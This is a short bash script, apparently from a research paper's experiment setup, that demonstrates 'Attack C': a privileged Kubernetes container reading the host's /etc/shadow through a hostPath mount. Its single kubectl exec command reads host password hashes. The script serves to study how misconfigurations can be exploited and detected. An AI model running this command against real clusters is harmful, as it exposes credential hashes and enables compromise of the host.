#!/bin/bash
# Attack C — Host-filesystem access (paper §3.6, enabled by M3).
# The privileged container reads the host /etc/shadow via the hostPath mount.
# This is a host-local action; per the paper it is evidence of misconfiguration
# exploitability, not a directly detectable Hubble network-flow event.
set -euo pipefail

echo "[Attack C] Reading host /etc/shadow through the privileged container's /host mount ..."
kubectl exec -n attacker deploy/attacker-privileged -- cat /host/etc/shadow
